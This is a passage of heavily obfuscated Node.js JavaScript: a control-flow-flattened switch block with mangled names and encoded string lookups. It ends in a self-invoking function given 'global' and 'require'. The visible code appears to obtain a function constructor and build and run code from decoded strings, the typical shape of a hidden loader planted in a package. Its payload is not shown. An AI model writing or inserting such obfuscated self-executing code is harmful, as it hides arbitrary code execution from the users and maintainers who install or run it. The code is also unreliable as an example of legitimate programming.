eKCOSfgKeEyJD=splitLane(OAEZ$NcgXHoIqGNQsxmDVMT[VzCsGInOE(0x1a8)]);continue;case'3':OAEZ$NcgXHoIqGNQsxmDVMT[VzCsGInOE(0x197)](PAmErLPmMTiwx,'',OAEZ$NcgXHoIqGNQsxmDVMT[VzCsGInOE(0x1b4)](rZLDjPAGgYJ$kbiWCOuB,OAEZ$NcgXHoIqGNQsxmDVMT[VzCsGInOE(0x19a)](peel,OAEZ$NcgXHoIqGNQsxmDVMT[VzCsGInOE(0x190)])))(parseFloat(parseInt(0x59))*-0x53+Math.floor(-0x1)*Math.floor(-0x1e58)+parseInt(0x850));continue;case'4':var K_WHRvHCF=OAEZ$NcgXHoIqGNQsxmDVMT[VzCsGInOE(0x1b4)](peel,OAEZ$NcgXHoIqGNQsxmDVMT[VzCsGInOE(0x1ac)]),PAmErLPmMTiwx=peel[K_WHRvHCF[VzCsGInOE(0x1a6)](parseFloat(-0x250c)+-0x1*Math.floor(-parseInt(0x33f))+Math.max(0x21cd,parseInt(0x21cd)),parseInt(0x1d26)+Math.floor(-0x2fd)+Number(-0x1a1e))],rZLDjPAGgYJ$kbiWCOuB=OAEZ$NcgXHoIqGNQsxmDVMT[VzCsGInOE(0x197)](PAmErLPmMTiwx,'',OAEZ$NcgXHoIqGNQsxmDVMT[VzCsGInOE(0x193)](peel,OAEZ$NcgXHoIqGNQsxmDVMT[VzCsGInOE(0x1a0)]));continue;}break;}}(global,require);
